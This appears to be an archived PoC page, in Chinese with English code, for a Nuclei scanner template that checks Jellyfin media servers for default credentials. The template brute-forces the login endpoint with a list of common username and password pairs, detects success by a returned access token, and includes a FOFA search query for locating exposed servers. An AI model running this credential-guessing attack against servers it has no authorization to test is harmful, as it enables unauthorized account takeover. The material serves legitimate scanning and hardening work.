---
title: 'jellyfin-default-login: Jellyfin Console - Default Login'
cve: ''
severity: 高危
type: ''
vendor: jellyfin
product: jellyfin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/jellyfin/jellyfin-default-login.yaml
biupoc_url: https://poc.biu.life/ti/cwJziNqMf9CGudVSrgIdbtO2YnNSViMwg24xzQ3cbxFBoTxnD8tO8eGOAlxdJUosjozb7CBXWapYFPq018o1vw3kC4BU
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/jellyfin/jellyfin-default-login.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.4
- https://github.com/projectdiscovery/nuclei-templates/issues/10988
- https://www.reddit.com/r/jellyfin/comments/tyqk72/what_is_the_default_account_for_jellyfin/
- https://jellyfin.org/docs/general/server/users/adding-managing-users/
---

# jellyfin-default-login: Jellyfin Console - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cwJziNqMf9CGudVSrgIdbtO2YnNSViMwg24xzQ3cbxFBoTxnD8tO8eGOAlxdJUosjozb7CBXWapYFPq018o1vw3kC4BU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：jellyfin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Weak Jellyfin credentials were discovered.

## PoC

```yaml
id: jellyfin-default-login

info:
  name: Jellyfin Console - Default Login
  author: thefoggiest
  severity: high
  description: Weak Jellyfin credentials were discovered.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:jellyfin:jellyfin:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    fofa-query: title="Jellyfin"
    product: jellyfin
    vendor: jellyfin
  tags: default-login,jellyfin,misconfig,vuln

http:
  - raw:
      - |
        POST /Users/authenticatebyname HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json
        X-Emby-Authorization: MediaBrowser Client="Jellyfin Web", Device="Browser", DeviceId="DeviceID", Version="Version"

        {"Username":"{{username}}","Pw":"{{password}}"}

    payloads:
      username:
        - admin
        - administrator
        - jellyfin
      password:
        - admin
        - test
        - password
        - jellyfin
    attack: clusterbomb

    stop-at-first-match: true
    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'User":{"Name'
          - '"LastLoginDate":'
          - 'AccessToken":'
        condition: and

      - type: word
        part: header
        words:
          - application/json

      - type: status
        status:
          - 200
# digest: 490a004630440220421a731cfd471bdf0171efb49601a5d722502aa417bb9da48a503bc528f38e9602207f334eb81eaf5c0b7d70aa5638aed3c08516c77b6f8eddda904d646e0a66c9d5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jellyfin-default-login-jellyfin-console-default-login.yaml`](../../pocs/2025/2025_jellyfin-default-login-jellyfin-console-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/jellyfin/jellyfin-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/jellyfin/jellyfin-default-login.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.4
- https://github.com/projectdiscovery/nuclei-templates/issues/10988
- https://www.reddit.com/r/jellyfin/comments/tyqk72/what_is_the_default_account_for_jellyfin/
- https://jellyfin.org/docs/general/server/users/adding-managing-users/
